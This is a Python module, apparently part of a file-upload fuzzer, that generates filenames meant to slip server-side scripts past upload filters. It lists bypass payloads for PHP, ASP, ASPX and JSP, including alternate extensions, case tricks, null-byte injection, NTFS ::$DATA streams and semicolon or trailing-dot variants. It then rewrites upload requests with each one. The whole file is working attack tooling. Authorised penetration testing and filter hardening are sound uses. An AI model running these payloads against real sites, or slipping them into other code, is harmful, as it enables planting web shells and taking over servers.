# -*- coding: utf-8 -*-
"""后缀绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import MAX_FILENAME_LENGTH


class SuffixBypassStrategy(FuzzStrategy):
    name = "suffix"
    description = "File extension bypass techniques"
    category = "suffix"

    BYPASS_PATTERNS = {
        'php': [
            'php3', 'php4', 'php5', 'php7', 'php8', 'phtml', 'pht', 'phar', 'phps',
            'php1', 'php2', 'pgif',
            'pHp', 'PhP', 'PHP', 'pHP', 'PHp', 'phP',
            'pphphp', 'phphpp', 'pphp',
            'php%00', 'php%00.jpg', 'php\x00.jpg',
            'php.jpg', 'php.png', 'php.gif', 'jpg.php', 'png.php',
            'php ', 'php.', 'php..', 'php::$DATA', 'php:$DATA',
            'php;.jpg', 'php;jpg', 'php;.png',
            'php/.jpg', 'php\\.jpg',
            'p%68p', '%70hp', 'ph%70',
            'p;hp', 'p hp', 'ph p', 'p.hp',
        ],
        'asp': [
            'asa', 'cer', 'cdx', 'htr',
            'asp ', 'asp.', 'asp;.jpg', 'asp;jpg',
            'asp%00', 'asp%00.jpg', 'asp::$DATA',
            'aSp', 'AsP', 'ASP', 'aSP', 'Asp',
            'aspasp', 'aasps', 'aspas',
            'a;sp', 'as p', 'a.sp',
        ],
        'aspx': [
            'ashx', 'asmx', 'asax', 'ascx', 'soap', 'rem', 'axd',
            'aspx ', 'aspx.', 'aspx;.jpg',
            'aSpX', 'ASPX', 'AsPx', 'ASpx', 'aspX',
            'aspxaspx', 'aaspxspx',
        ],
        'jsp': [
            'jspa', 'jsps', 'jspx', 'jspf', 'jsw', 'jsv', 'jtml',
            'jsp ', 'jsp.', 'jsp;.jpg',
            'jSp', 'JsP', 'JSP', 'jSP', 'Jsp',
            'jsp%00', 'jsp%00.jpg',
            'jspjsp', 'jjsps',
        ],
    }

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename
        generated = set()

        for lang in self.config.target_languages:
            if lang not in self.BYPASS_PATTERNS:
                continue

            for pattern in self.BYPASS_PATTERNS[lang]:
                new_filename = "{}.{}".format(base_name, pattern)

                if new_filename in generated:
                    continue
                generated.add(new_filename)

                if len(new_filename) > MAX_FILENAME_LENGTH:
                    continue

                yield self._replace_filename(template, filename_match, new_filename)
